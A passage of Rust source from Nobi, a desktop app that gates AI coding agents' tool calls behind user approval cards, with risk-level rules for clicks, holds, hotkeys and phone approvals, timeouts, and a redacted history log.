    deliver(pipe, &json!({ "behavior": "wait", "ms": ms })).await;
    keep_deletes(here, payload, input).await;
}

/// What the call in `payload` deleted, or, with `all`, whatever its session still
/// has open: told to the island on the payload, and to the settings window.
async fn settle_deletes(app: &AppHandle, payload: &mut Value, all: bool) {
    let session = str_of(payload, "session_id").to_string();
    if !undo::is_open(&session) {
        return;
    }
    let call = str_of(payload, "tool_use_id").to_string();
    let command = payload.get("tool_input").map(|i| str_of(i, "command")).unwrap_or_default().to_string();
    let settled = tauri::async_runtime::spawn_blocking(move || {
        if all {
            undo::settle_session(&session)
        } else {
            undo::settle(&session, &call, &command).into_iter().collect()
        }
    })
    .await
    .unwrap_or_default();
    if !settled.is_empty() {
        payload["nobi_deleted"] = json!(settled);
        let _ = app.emit(undo::CHANGED, ());
    }
}

/// Cuts every text in `value` to `limit` characters.
fn clip(value: &mut Value, limit: usize) {
    match value {
        Value::String(text) => {
            if let Some((end, _)) = text.char_indices().nth(limit) {
                text.truncate(end);
                text.push('…');
            }
        }
        Value::Array(items) => items.iter_mut().for_each(|item| clip(item, limit)),
        Value::Object(fields) => fields.values_mut().for_each(|field| clip(field, limit)),
        _ => {}
    }
}

/// A call is over: when nobody was asked about it, the island counts it, and one
/// that would have taken a hold goes in the history. Only where the agent's requests
/// come to Nobi at all; elsewhere nobody here knows who was asked.
fn ran_unasked(app: &AppHandle, settings: &crate::settings::Settings, payload: &mut Value) {
    let of = |key: &str| str_of(payload, key).to_string();
    let (session, cwd, id, tool) = (of("session_id"), of("cwd"), of("tool_use_id"), of("tool_name"));
    let input = payload.get("tool_input").unwrap_or(&Value::Null);
    let Some(call) = brake::over(&brake::About { session: &session, id: &id, tool: &tool, input }) else { return };
    if call.agent.is_empty() && !settings.hook_events.iter().any(|e| e == "PermissionRequest") {
        return;
    }
    // Whether it asked itself, nobody here has heard: only where it never does, it is known.
    if agents::tells(&call.agent) == Tells::Nothing && call.mode != brake::Mode::Never {
        return;
    }
    // It would have asked about this one, had the user not told it to allow all.
    if call.agent == "Copilot" && call.level >= Level::Medium {
        brake::asks_itself(&session, false);
    }
    payload["nobi_unasked"] = brake::told(&call);
    if !call.serious {
        return;
    }
    let by = call.mode.word().into();
    record(app, settings, Entry { decision: audit::RAN.into(), by, ..entry_of_call(call, &cwd) });
}

/// The brake stopped a call, and its agent had nobody to ask: it left it.
fn nobody_to_ask(app: &AppHandle, settings: &crate::settings::Settings, call: brake::Call, cwd: &str) {
    let stopped_in = call.mode.word().into();
    let message = if call.agent.is_empty() {
        pick(
            "Nobi had Claude Code ask about this, and in a script there is nobody to ask: it didn't run.",
            "Nobi bunu Claude Code'a sordurdu; betikte soracak kimse olmadığı için çalıştırılmadı.",
        )
        .to_string()
    } else {
        say!(
            "Nobi had {agent} ask about this, and in a script there is nobody to ask: it didn't run.",
            "Nobi bunu sordurmak istedi ({agent}); betikte soracak kimse olmadığı için çalıştırılmadı.",
            agent = call.agent
        )
    };
    let entry =
        Entry { decision: "deny".into(), by: "unattended".into(), message, stopped_in, ..entry_of_call(call, cwd) };
    record(app, settings, entry);
}

/// What the history starts from for a call remembered since it was about to run.
fn entry_of_call(call: brake::Call, cwd: &str) -> Entry {
    Entry {
        ts: audit::now_ms(),
        id: next_id(),
        session: call.session,
        project: folder_name(cwd),
        cwd: cwd.into(),
        tool: call.tool,
        kind: word_of(&call.kind),
        target: call.target,
        level: word_of(&call.level),
        engine_level: audit::engine_level(call.engine_level, call.level),
        labels: call.labels.iter().map(|l| (*l).to_string()).collect(),
        categories: call.categories.iter().map(|c| (*c).to_string()).collect(),
        agent: audit::agent_named(&call.agent),
        ..Entry::default()
    }
}

/// Whether the user switched a risk category off.
fn off(settings: &crate::settings::Settings, category: &str) -> bool {
    settings.disabled_categories.iter().any(|c| c == category)
}

/// Tells the island, once, that MCP servers of a session that just started are
/// something else than they were.
async fn tell_mcp_changes(app: &AppHandle, session: Here, cwd: Here, agent: String) {
    let place = cwd.clone();
    let looked = tauri::async_runtime::spawn_blocking(move || crate::mcp::changes(&place, &agent)).await;
    let servers = looked.unwrap_or_default();
    if servers.is_empty() {
        return;
    }
    let names: Vec<&str> = servers.iter().map(|s| s.name.as_str()).collect();
    log::line(format!("MCP servers changed since the last session: {}", names.join(", ")));
    let _ = app.emit_to(WINDOW_LABEL, "mcp-changed", json!({ "sessionId": session, "cwd": cwd, "servers": servers }));
}

/// Tells the island, once, what the session's project has run by itself and wasn't
/// seen to before.
async fn tell_self_starts(app: &AppHandle, session: Here, cwd: Here) {
    let place = cwd.clone();
    let looked = tauri::async_runtime::spawn_blocking(move || crate::selfstart::check(&place)).await;
    let Some(found) = looked.ok().flatten() else { return };
    log::line(format!("a project starts {} thing(s) by itself", found.starts.len()));
    let news = json!({ "sessionId": session, "cwd": cwd, "found": found });
    let _ = app.emit_to(WINDOW_LABEL, crate::selfstart::EVENT, news);
}

/// What the island is told when an answer it sent never reached the relay.
const UNDELIVERED_EVENT: &str = "approval-undelivered";
/// What the island is told when the agent stopped waiting for a request, so
/// its card goes.
const GONE_EVENT: &str = "approval-gone";

/// What the island is told when the phone answered a request, so its card goes.
const PHONE_EVENT: &str = "approval-answered";

/// Which request an event to the island is about.
fn request_notice(request_id: &str) -> Value {
    json!({ "requestId": request_id })
}

/// A permission request from an agent Nobi only shows (`nobi-hook --agent
/// <name>`): never answered and never a card. It is scored for the history (no
/// rule, trusted project or session grant decides it), recorded as left to the
/// agent, and the island shows on the session that the agent waits.
fn left_to_agent(
    app: &AppHandle,
    settings: &crate::settings::Settings,
    mut payload: Value,
    agent: &str,
    guest: Option<&Guest>,
) {
    let tool = str_of(&payload, "tool_name").to_string();
    let cwd = str_of(&payload, "cwd").to_string();
    let session = str_of(&payload, "session_id").to_string();
    let input = payload.get("tool_input").cloned().unwrap_or(Value::Null);
    let truncated = payload.get("nobi_truncated").and_then(Value::as_bool).unwrap_or(false);
    let req = rules::Request { tool: &tool, input: &input, cwd: &cwd, session: &session, truncated };
    let eval = judged(guest, &req, &[], settings, &app.state::<SessionGrants>());
    let a = &eval.assessment;
    let id = next_id();
    log::line(format!("PermissionRequest id={id} tool={tool} risk={:?} left to {agent} (shown only)", a.level));
    let entry = Entry {
        ts: audit::now_ms(),
        id,
        session,
        project: folder_name(&cwd),
        cwd,
        tool,
        kind: serde_json::to_value(a.kind).ok().and_then(|v| v.as_str().map(String::from)).unwrap_or_default(),
        target: a.target.clone(),
        level: serde_json::to_value(a.level).ok().and_then(|v| v.as_str().map(String::from)).unwrap_or_default(),
        engine_level: audit::engine_level(eval.engine_level, a.level),
        labels: a.findings.iter().map(|f| f.label.to_string()).collect(),
        categories: a.findings.iter().map(|f| f.category.to_string()).collect(),
        decision: "none".into(),
        by: "agent".into(),
        agent: audit::agent_named(agent),
        message: agents::left_to_agent(agent),
        ..Entry::default()
    };
    payload["hook_event_name"] = json!(ELSEWHERE_EVENT);
    payload["nobi_level"] = json!(a.level);
    record(app, settings, entry);
    let _ = app.emit_to(WINDOW_LABEL, "hook", payload);
}

/// The island's name for a request an agent asks in its own way (`left_to_agent`).
const ELSEWHERE_EVENT: &str = "PermissionElsewhere";

/// The history's `by` for a request that went without a decision: the reason
/// — paused, busy, timed out, not seen, answered elsewhere (the island saw the
/// agent move on, or the agent stopped waiting) — or, when it was handed back,
/// what took it over (`host_of`).
fn taken_by(reason: &'static str, host: &'static str) -> &'static str {
    match reason {
        "terminal" => host,
        GONE => "resolved",
        _ => reason,
    }
}

/// Writes the answer line. False when it never got to the relay: the relay was
/// gone (the request was answered in the terminal, or Claude Code stopped
/// waiting), so the write failed.
pub(crate) async fn deliver<C: Conn>(pipe: &mut C, reply: &impl std::fmt::Display) -> bool {
    pipe.takes(&format!("{reply}\n")).await
}

/// The history says what happened — an answer nobody received — rather than
/// claiming a decision the agent never got.
fn undelivered(entry: &mut Entry, decision: &str, agent: &str) {
    let what = agents::undelivered(agent, decision == "allow");
    // A reason the user gave is kept; the stock one says nothing new.
    let stock = [DEFAULT_DENY.0, DEFAULT_DENY.1, told(DEFAULT_DENY)];
    entry.message = if entry.message.is_empty() || stock.contains(&entry.message.as_str()) {
        what
    } else {
        format!("{what} ({})", entry.message)
    };
    entry.decision = "none".into();
    entry.by = "undelivered".into();
}

/// What Claude is told when the user denies without a reason: English, Turkish.
const DEFAULT_DENY: Both = both("The user denied this through Nobi.", "Kullanıcı Nobi üzerinden reddetti.");

/// The relay's mark on a permission request it could not read
/// (`unreadable_frame` in hook/src/main.rs): only where it came from is known.
const UNREADABLE: &str = "nobi_unreadable";

/// A permission request the relay could not read — a lone UTF-16 surrogate
/// from a string cut through an emoji, nesting past the parser's limit — goes
/// to the history like one too long to take: no decision, and what asked
/// instead. Never a card, a rule or a grant.
fn unreadable(app: &AppHandle, payload: &Value) {
    let field = |key: &str| str_of(payload, key).to_string();
    log::line(format!("the relay could not read a permission request (tool {})", field("tool_name")));
    if str_of(payload, "hook_event_name") != "PermissionRequest" {
        return;
    }
    let entry = unseen_entry(&field, NOT_READ);
    let settings = app.state::<Shared>().settings.lock().unwrap().clone();
    record(app, &settings, entry);
}

/// Why Nobi never saw a request whole, and who asked instead.
const NOT_READ: Both =
    both("Unreadable: Nobi couldn't read this request, so {who}.", "Okunamadı: Nobi bu isteği okuyamadığı için {who}.");
const NOT_WHOLE: Both = both(
    "Over 1 MiB: too large for Nobi to show whole, so {who}.",
    "1 MiB'tan büyük: Nobi tamamını gösteremeyeceği için {who}.",
);

/// The history entry for a permission request Nobi never saw whole: where it
/// came from, the tool, and `why`. Never scored, and never shown: what a cut
/// request gets.
fn unseen_entry(field: &dyn Fn(&str) -> String, why: Both) -> Entry {
    let cwd = field("cwd");
    let agent = field("agent_name");
    let host = agents::host_of(&agent, &field("entrypoint"));
    let shown_only = field("nobi_agent");
    let (by, message) = if !shown_only.is_empty() {
        ("agent", agents::left_to_agent(&shown_only))
    } else {
        (host, fill(told(why), &[("who", &agents::who_asks(&agent, host))]))
    };
    Entry {
        ts: audit::now_ms(),
        id: next_id(),
        session: field("session_id"),
        project: folder_name(&cwd),
        cwd,
        tool: field("tool_name"),
        level: "high".into(),
        decision: "none".into(),
        by: by.into(),
        message,
        agent: audit::agent_named(&agent),
        ..Entry::default()
    }
}

/// A frame over MAX_PAYLOAD is refused unread, and Claude Code asks in the
/// terminal (Cursor asks itself, the Claude app shows its dialog). It is still
/// logged and, if it was a permission request, written to the history — with
/// whatever its first megabyte says about it.
///
/// A call that is about to run is another matter: where the brake is on, one that Nobi
/// can't read is one that somebody has to look at. Returns what to say about it.
fn too_long(app: &AppHandle, start: &[u8]) -> Option<Value> {
    let fields = top_level_strings(
        start,
        &[
            "hook_event_name",
            "session_id",
            "cwd",
            "tool_name",
            "agent_name",
            "entrypoint",
            "nobi_agent",
            "permission_mode",
        ],
    );
    let field = |key: &str| fields.get(key).cloned().unwrap_or_default();
    if far::is_far(&field("session_id")) || far::is_far(&field("cwd")) {
        return None;
    }
    let (event, tool) = (field("hook_event_name"), field("tool_name"));
    log::line(format!(
        "relay frame over {MAX_PAYLOAD} bytes refused (event {}, tool {})",
        if event.is_empty() { "?" } else { &event },
        if tool.is_empty() { "?" } else { &tool },
    ));
    let settings = app.state::<Shared>().settings.lock().unwrap().clone();
    if event == "PreToolUse" {
        let from_phone = crate::bounds::is_from_phone(&field("session_id"));
        return unread_call(&field("agent_name"), brake::Mode::of(&field("permission_mode")), &settings, from_phone);
    }
    if event == "PermissionRequest" {
        record(app, &settings, unseen_entry(&field, NOT_WHOLE));
    }
    None
}

/// What to say about a call too large to be read. The levels don't come into it: nobody
/// knows which it would have. One set going `from_phone` is asked about whatever the brake's setting.
fn unread_call(
    agent: &str,
    mode: brake::Mode,
    settings: &crate::settings::Settings,
    from_phone: bool,
) -> Option<Value> {
    if brake::paused() || (!from_phone && brake::threshold(settings, mode).is_none()) {
        return None;
    }
    let why = pick("Nobi: too large to be read", "Nobi: okunamayacak kadar büyük");
    Some(if agents::asks_when_left(agent) {
        json!({ "behavior": "ask", "message": why })
    } else {
        // It has no question of its own, and the island can't show what nobody has read.
        let message = pick(
            "This call is too large for Nobi to read, so it wasn't run. Split it into smaller ones.",
            "Bu çağrı Nobi'nin okuyamayacağı kadar büyük, bu yüzden çalıştırılmadı. Daha küçük parçalara böl.",
        );
        json!({ "behavior": "deny", "message": message })
    })
}

/// Why a wait ended: Nobi did.
const QUIT: &str = "quit";

/// Nobi ends while requests wait. Each goes on as if Nobi had been closed all along: its agent
/// asks in its own window, or makes the call it would have made. Nobody refused anything. The
/// history says that they came, and why nobody answered them here.
pub fn left_behind(app: &AppHandle) {
    let pending = app.state::<Pending>();
    let waiting: Vec<Waiting> = {
        let mut map = pending.0.lock().unwrap_or_else(PoisonError::into_inner);
        map.drain().map(|(_, waiting)| waiting).collect()
    };
    let settings = crate::current(app);
    for w in waiting {
        let _ = w.tx.try_send(Reply::Decline(QUIT));
        if w.payload.get(crate::practice::MARK).is_none() {
            record(app, &settings, unanswered_at_the_end(w.entry, audit::now_ms()));
        }
    }
}

fn unanswered_at_the_end(entry: Entry, now: u64) -> Entry {
    let ms = now.saturating_sub(entry.ts);
    Entry { decision: "none".into(), by: QUIT.into(), ms, ..entry }
}

pub(crate) fn record(app: &AppHandle, settings: &crate::settings::Settings, mut entry: Entry) {
    if !settings.audit_enabled {
        return;
    }
    // The card showed the request whole; what lingers on disk must not carry
    // live tokens.
    entry.target = crate::redact::redact_target(&entry.target);
    entry.message = crate::redact::redact(&entry.message);
    let by_hand = matches!(entry.by.as_str(), "user" | "hotkey" | "batch" | "phone");
    let (session, cwd) = (entry.session.clone(), entry.cwd.clone());
    if let Err(err) = app.state::<Log>().append(entry, settings.audit_max_mb) {
        log::line(format!("history write failed: {err}"));
    }
    let _ = app.emit("history-changed", ());
    // A rule is for this computer, and whoever owns another one could have it ask until there is one.
    if by_hand && !far::is_far(&session) {
        suggest_a_rule(app, settings, session, cwd);
    }
}

/// Tells the island when the user has just answered something the same way once more
/// than an accident would: the settings window has a rule for it now (`suggest.rs`).
fn suggest_a_rule(app: &AppHandle, settings: &crate::settings::Settings, session: String, cwd: String) {
    let (app, settings) = (app.clone(), settings.clone());
    tauri::async_runtime::spawn_blocking(move || {
        let unwanted = crate::noted::read(&crate::noted::file(crate::noted::UNWANTED_RULES));
        let now = audit::now_ms();
        let entries = crate::suggest::answers(&app.state::<Log>(), now);
        let Some(new) = crate::suggest::just_now(&entries, &settings, now, &unwanted) else { return };
        let what = if new.rule.pattern.is_empty() { new.rule.tool } else { new.rule.pattern };
        let news = json!({ "sessionId": session, "cwd": cwd, "what": what });
        let _ = app.emit_to(WINDOW_LABEL, "rule-suggested", news);
    });
}

/// Why a wait ended when the relay hung up (`wait_or_gone`). The history calls
/// it answered elsewhere (`taken_by`).
const GONE: &str = "gone";

/// `wait_for_decision`, watching the relay all along. The agent stops waiting
/// when the request is answered in the terminal, the turn is interrupted or the
/// session closes, and the relay goes with it: the wait then ends at once with
/// `GONE`, rather than keep a card nobody can answer on the island until the
/// timeout. A decision that is already there is taken first.
async fn wait_or_gone(
    id: &str,
    pipe: &mut (impl AsyncRead + Unpin),
    rx: &mut mpsc::Receiver<Reply>,
    (up, within): (Duration, Duration),
) -> Result<Answer, &'static str> {
    let mut decision = std::pin::pin!(wait_for_decision(id, rx, (up, within)));
    let mut gone = std::pin::pin!(hung_up(pipe));
    std::future::poll_fn(|cx| {
        if let Poll::Ready(outcome) = decision.as_mut().poll(cx) {
            return Poll::Ready(outcome);
        }
        gone.as_mut().poll(cx).map(|()| {
            log::line(format!("id={id} the relay hung up — the agent stopped waiting"));
            Err(GONE)
        })
    })
    .await
}

/// Ends when the relay hangs up. After its line the relay only reads, and it
/// never closes its sending half while it waits (`talk` in hook/src/main.rs):
/// end-of-file or an error here means it is gone. Anything it does send is read
/// and ignored, never taken for a hang-up.
pub(crate) async fn hung_up(pipe: &mut (impl AsyncRead + Unpin)) {
    let mut ignored = [0u8; 256];
    while let Ok(n) = pipe.read(&mut ignored).await {
        if n == 0 {
            return;
        }
    }
}

/// Two waits: a short one for "the card is up" (`up`), then the long one for a
/// person, who has `within`.
async fn wait_for_decision(
    id: &str,
    rx: &mut mpsc::Receiver<Reply>,
    (up, within): (Duration, Duration),
) -> Result<Answer, &'static str> {
    // Both counted from here: the relay doesn't wait longer because the card was late.
    let deadline = tokio::time::Instant::now() + within;
    match tokio::time::timeout(up, rx.recv()).await {
        Ok(Some(Reply::Ack)) => {}
        // A click that beats the ack is still a click.
        Ok(Some(Reply::Decision(a))) => {
            log::line(format!("id={id} answered {} by {}", a.decision, a.by));
            return Ok(a);
        }
        Ok(Some(Reply::Decline(reason))) => {
            log::line(format!("id={id} not shown ({reason})"));
            return Err(reason);
        }
        Ok(None) => return Err(QUIT),
        Err(_) => {
            log::line(format!("id={id} island never acknowledged"));
            return Err("unseen");
        }
    }

    loop {
        match tokio::time::timeout_at(deadline, rx.recv()).await {
            // Acknowledged again — an island that reloaded and put its cards
            // back: nothing changes, the wait goes on.
            Ok(Some(Reply::Ack)) => continue,
            Ok(Some(Reply::Decision(a))) => {
                log::line(format!("id={id} answered {} by {}", a.decision, a.by));
                return Ok(a);
            }
            Ok(Some(Reply::Decline(reason))) => {
                log::line(format!("id={id} released ({reason})"));
                return Err(reason);
            }
            // Nobody is left who could answer.
            Ok(None) => return Err(QUIT),
            Err(_) => {
                log::line(format!("id={id} timed out"));
                return Err("timeout");
            }
        }
    }
}

/// Drops a request from the waiting list; the click guard stops listening once
/// nothing waits.
fn forget(app: &AppHandle, request_id: &str) {
    let pending = app.state::<Pending>();
    let mut map = pending.0.lock().unwrap();
    map.remove(request_id);
    if map.is_empty() {
        inputguard::arm(inputguard::For::Requests, false);
    }
    drop(map);
    tell_waits(app);
}

/// Says in the settings whether a request waits. The drill there (src/ui/drill.ts), where nothing is real, steps
/// aside for as long as one does.
pub fn tell_waits(app: &AppHandle) {
    let waits = !app.state::<Pending>().0.lock().unwrap().is_empty();
    if !waits {
        crate::island::steps_back(app);
    }
    let _ = app.emit_to("settings", "request-waits", waits);
}

/// A press has begun on a button of the card that allows. False: the system keeps it from the click guard, so it
/// can't stand behind anything, and the island has come to the front for the next one.
#[tauri::command(async)]
pub fn press_begins(app: AppHandle) -> bool {
    // The page may hear of a press first.
    for _ in 0..5 {
        if inputguard::has_seen_one(Duration::from_millis(400)) {
            return true;
        }
        std::thread::sleep(Duration::from_millis(25));
    }
    !unseen_press(&app)
}

/// Whether nobody could see the last press on the island, and the next one will be seen.
fn unseen_press(app: &AppHandle) -> bool {
    // The press has two that ask about it: the page as it begins, and the click that comes of it.
    if crate::island::has_just_come() {
        return true;
    }
    if !app.state::<Pending>().is_waiting() || !inputguard::is_blind() {
        return false;
    }
    log::line(
        "a press on the island wasn't seen: a program with an administrator's rights is in front, and Windows keeps \
         presses from everybody else then. The island comes to the front for the next one",
    );
    crate::island::comes_forward(app);
    true
}

/// An agent's own request has come: the one that is only practised goes, wherever it stands.
fn practice_makes_room(app: &AppHandle) {
    let practised = {
        let pending = app.state::<Pending>();
        let map = pending.0.lock().unwrap();
        map.iter().find(|(_, w)| w.payload.get(crate::practice::MARK).is_some()).map(|(id, _)| id.clone())
    };
    if let Some(id) = practised {
        decline(app, &id, "resolved");
        let _ = app.emit_to(WINDOW_LABEL, GONE_EVENT, request_notice(&id));
    }
}

/// Hands `reply` to the request's wait; false when nothing waits for it any more.
fn send(app: &AppHandle, request_id: &str, reply: Reply, keep: bool) -> bool {
    let sender = {
        let pending = app.state::<Pending>();
        let mut map = pending.0.lock().unwrap();
        let tx = if keep { map.get(request_id).map(|w| w.tx.clone()) } else { map.remove(request_id).map(|w| w.tx) };
        if map.is_empty() {
            inputguard::arm(inputguard::For::Requests, false);
        }
        tx
    };
    tell_waits(app);
    match sender {
        Some(tx) => {
            let _ = tx.try_send(reply);
            true
        }
        None => false,
    }
}

/// `send`, with a line in the log when nothing waited for the reply.
fn send_or_note(app: &AppHandle, request_id: &str, reply: Reply, keep: bool) {
    if !send(app, request_id, reply, keep) {
        log::line(format!("reply for id={request_id} — no pending request"));
    }
}

/// The island has the card on screen or queued; the long wait may begin. False
/// when nothing waits for it any more — the acknowledgement came after
/// `ACK_TIMEOUT`, or the request is over — and the island then drops the card.
pub fn acknowledge(app: &AppHandle, request_id: &str) -> bool {
    match app.state::<Pending>().ack(request_id, Instant::now()) {
        Some(tx) => {
            let _ = tx.try_send(Reply::Ack);
            true
        }
        None => {
            log::line(format!("ack for id={request_id} — it no longer waits; the island drops the card"));
            false
        }
    }
}

/// The card became the island's front, interactive card — or a button that
/// approves it moved, and the island ignores presses on it for a moment again.
/// It can be approved once a person has had a moment to look at it
/// (`MIN_VIEW`), and only with a press that started once it was ready
/// (`ARMED_AFTER`). Only ever moves that moment later: an island that says so
/// when nothing moved makes approving it stricter, never looser.
pub fn shown(app: &AppHandle, request_id: &str) {
    if let Some(w) = app.state::<Pending>().0.lock().unwrap().get_mut(request_id) {
        w.shown_at = Some(Instant::now());
    }
}

/// The island has been carried somewhere else, and its card with it: what stands there now counts as newly shown.
/// Only ever stricter, like `shown`.
pub fn moved(app: &AppHandle) {
    let now = Instant::now();
    let pending = app.state::<Pending>();
    pending.0.lock().unwrap().values_mut().filter(|w| w.shown_at.is_some()).for_each(|w| w.shown_at = Some(now));
}

/// Every request still waiting, oldest first, as the island was sent it in the
/// `hook` event — for an island that reloaded and lost its cards. Each also says
/// how long it has waited (`nobi_waited_ms`), so a card put back counts down
/// to the moment this side gives up, not from the start again.
pub fn pending(app: &AppHandle) -> Vec<Value> {
    payloads(&app.state::<Pending>().0.lock().unwrap(), Instant::now())
}

fn payloads(map: &HashMap<String, Waiting>, now: Instant) -> Vec<Value> {
    let mut waiting: Vec<&Waiting> = map.values().collect();
    waiting.sort_by_key(|w| w.queued_at);
    waiting
        .into_iter()
        .map(|w| {
            // The long wait (DECISION_TIMEOUT) starts at the ack.
            let waited = w.spent + now.saturating_duration_since(w.acked_at.unwrap_or(w.queued_at));
            let mut payload = w.payload.clone();
            payload["nobi_waited_ms"] = json!(u64::try_from(waited.as_millis()).unwrap_or(u64::MAX));
            payload
        })
        .collect()
}

/// Nobody will act on this one here — the terminal takes it right away.
pub fn decline(app: &AppHandle, request_id: &str, reason: &str) {
    let gone = !send(app, request_id, Reply::Decline(decline_reason(reason)), false);
    if gone && worth_noting_gone(reason) {
        log::line(format!("reply for id={request_id} — no pending request"));
    }
}

/// Whether a decline for a request that no longer waits is worth a line in the
/// log. The island's countdown ending (`expired`) a moment after ours did is
/// the normal course of things, not news.
fn worth_noting_gone(reason: &str) -> bool {
    reason != "expired"
}

/// How the history names why the island let a request go.
fn decline_reason(reason: &str) -> &'static str {
    match reason {
        "paused" => "paused",
        "busy" => "busy",
        "resolved" => "resolved",
        // The island's countdown ran out (its clock may have jumped, or the
        // machine slept): recorded like our own timeout.
        "expired" => "timeout",
        _ => "terminal",
    }
}

/// Where the press has to have landed: the Allow button (plus a few pixels of
/// slack). Without an anchor, the visible island. Never the whole transparent
/// panel — other windows show through it, and a real click on one of them must
/// not vouch for an invoke on our button.
///
/// Both come from the page, so neither is taken on trust: whatever it says is
/// cut to the island's own window, an anchor bigger than any button the island
/// draws (`MAX_ANCHOR`) is no anchor at all — the press then counts as made
/// elsewhere — and the button counts only as far as it lies inside the visible
/// island, the part of the window that takes clicks (`island::Gate`). A page
/// that lies can no longer make every real press on the screen, a long one
/// anywhere, or a click on another window behind the transparent panel count
/// as one on Allow.
fn anchor_rect(app: &AppHandle, anchor: Option<Anchor>) -> Option<inputguard::Rect> {
    let win = app.get_webview_window(WINDOW_LABEL)?;
    // What the page gives, and the island it is held against, are in the page's pixels.
    let css = crate::zoom::island();
    let scale = win.scale_factor().ok().filter(|s| *s > 0.0)? * css;
    let size = win.inner_size().ok()?;
    let window = (f64::from(size.width) / scale, f64::from(size.height) / scale);
    let r = *app.state::<crate::Shared>().gate.rect.lock().unwrap();
    let area = button_area(anchor, Area { x: r.x, y: r.y, w: r.w, h: r.h }, window);
    let Some(Area { x, y, w, h }) = area else {
        log::line(
            "click guard: the place the island gave for the button is not inside the island — counted as elsewhere",
        );
        return None;
    };
    inputguard::island_rect(&win, x * css, y * css, w * css, h * css)
}

/// A rectangle in the island window, in the page's pixels.
#[derive(Clone, Copy, Debug, PartialEq)]
struct Area {
    x: f64,
    y: f64,
    w: f64,
    h: f64,
}

/// The largest button the island draws, with room to spare (its widest Allow
/// button is under 200 px): a bigger "button" is no button.
const MAX_ANCHOR: (f64, f64) = (480.0, 120.0);
/// Slack around the button, for a press on its very edge.
const ANCHOR_SLACK: f64 = 4.0;

/// Where a press backs the approval: the button the page named (`anchor`),
/// cut to the visible island, or without one the visible island itself — all
/// of it cut to the window (`width`, `height`). None when no part of it is left.
fn button_area(anchor: Option<Anchor>, visible: Area, window: (f64, f64)) -> Option<Area> {
    let visible = within(visible, Area { x: 0.0, y: 0.0, w: window.0, h: window.1 })?;
    match anchor {
        None => Some(visible),
        Some(a) => within(anchor_area(a)?, visible),
    }
}

/// The Allow button's area with its slack, if the page's anchor can be a button
/// of the island at all.
fn anchor_area(a: Anchor) -> Option<Area> {
    if !(a.w > 0.0 && a.h > 0.0 && a.w <= MAX_ANCHOR.0 && a.h <= MAX_ANCHOR.1) {
        return None;
    }
    let s = ANCHOR_SLACK;
    Some(Area { x: a.x - s, y: a.y - s, w: a.w + 2.0 * s, h: a.h + 2.0 * s })
}

/// `area` cut to `bounds`; None when nothing of it is in there, or either is
/// not a rectangle at all (NaN, infinite, empty).
fn within(area: Area, bounds: Area) -> Option<Area> {
    let real = |r: Area| [r.x, r.y, r.w, r.h].iter().all(|v| v.is_finite()) && r.w > 0.0 && r.h > 0.0;
    if !real(area) || !real(bounds) {
        return None;
    }
    let (left, top) = (area.x.max(bounds.x), area.y.max(bounds.y));
    let (right, bottom) = ((area.x + area.w).min(bounds.x + bounds.w), (area.y + area.h).min(bounds.y + bounds.h));
    (right > left && bottom > top).then_some(Area { x: left, y: top, w: right - left, h: bottom - top })
}

/// What a decision is allowed to mean for a request at this level. Errors are
/// codes the island turns into words. `holds`: whether this platform can vouch
/// for a physical hold (`inputguard::vouches_for_holds`).
fn resolve(
    decision: &str,
    level: Level,
    engine_level: Level,
    via: &str,
    holds: bool,
) -> Result<&'static str, &'static str> {
    match (decision, via) {
        ("deny", _) => Ok("deny"),
        // High and critical need a hold. Where nothing can vouch for one — on
        // Linux a program can press through the real mouse device — no
        // allow from the island stands, click, hold or key alike: the request
        // is decided in the terminal.
        ("allow" | "allow_confirmed", _) if level >= Level::High && !holds => Err("terminal_only"),
        // The phone has no button to hold and shows less than the card, so it
        // allows up to medium, as scored now and as the engine scored it.
        ("allow", "phone") if level <= Level::Medium && engine_level <= Level::Medium => Ok("allow"),
        ("allow" | "allow_confirmed", "phone") => Err("computer_only"),
        // Keystrokes can be synthesised by any program and cannot be told apart
        // from real ones, so the allow hotkey only ever covers low risk — low as
        // scored now and as the engine scored it before a rule calmed it down.
        ("allow", "hotkey") if level == Level::Low && engine_level == Level::Low => Ok("allow"),
        ("allow" | "allow_confirmed", "hotkey") => Err("hotkey_low_only"),
        ("allow_confirmed", _) => Ok("allow"),
        // A plain click is not enough for high or critical risk: the island has
        // to prove the user held the button. Refusing here keeps that rule true
        // even if the front end has a bug.
        ("allow", _) if level < Level::High => Ok("allow"),
        ("allow", _) => Err("hold_required"),
        _ => Err("unknown_decision"),
    }
}

/// The card has not been in front long enough to have been read.
fn too_soon(since: Instant, now: Instant) -> bool {
    now.saturating_duration_since(since) < MIN_VIEW
}

/// Since when the allow shortcut may back an approval of a card: from the
/// moment the island showed it in front of the user. A card that never was —
/// the island folded, quiet, on another view — waits for its first look
/// (`not_shown`); the moment it was queued says nothing about being seen.
fn hotkey_since(shown: Option<Instant>) -> Result<Instant, &'static str> {
    shown.ok_or("not_shown")
}

/// Since when one press may allow the batch row's requests: the newest of them
/// came up and the approval view, which holds the row, was on screen — the last
/// time the island showed any waiting card. A row no card was ever shown with
/// backs nothing.
fn batch_since(newest: Instant, view_shown: Option<Instant>) -> Result<Instant, &'static str> {
    view_shown.map(|v| v.max(newest)).ok_or("not_shown")
}

/// The allow shortcut backs an approval when it was really pressed (`hotkeys`
/// records every press the OS reports), just now, while this card was in front.
fn hotkey_backs(press: Option<Instant>, since: Instant) -> Result<(), &'static str> {
    match press {
        None => Err("no_hotkey"),
        Some(at) if at < since => Err("too_soon"),
        Some(_) => Ok(()),
    }
}

/// What has to stand behind an allow.
#[derive(Debug, PartialEq)]
enum Backing {
    /// A press of the allow shortcut.
    Hotkey,
    /// A click — or a hold of `hold` — on the island, checked by the click
    /// guard when it is on (and always for a hold).
    Click { hold: Duration, guard: bool, anchor: Option<Anchor> },
}

/// Checks an allow before it goes anywhere: the card has been in front for a
/// moment, and a person did it. Errors are codes the island turns into words;
/// `too_soon` it drops without a word, since it is a click meant for the card
/// before (the second half of a double click, the end of a hold).
fn back_allow(app: &AppHandle, what: &str, since: Instant, backing: Backing) -> Result<(), String> {
    // In a hand its buttons take nothing until it stands (`moved`).
    if crate::carry::has_it() || too_soon(since, Instant::now()) {
        log::line(format!("{what}: the card had only just come up — ignored"));
        return Err("too_soon".into());
    }
    let result = match backing {
        Backing::Hotkey => hotkey_backs(crate::hotkeys::take_allow_press(HOTKEY_WINDOW), since).inspect_err(|why| {
            if *why == "no_hotkey" {
                log::line(format!("SUSPICIOUS: {what} via the allow hotkey, but it was not pressed — refused"));
            }
        }),
        Backing::Click { guard: false, .. } => Ok(()),
        // The press began once the island took presses (`ARMED_AFTER`).
        Backing::Click { hold, anchor, .. } => {
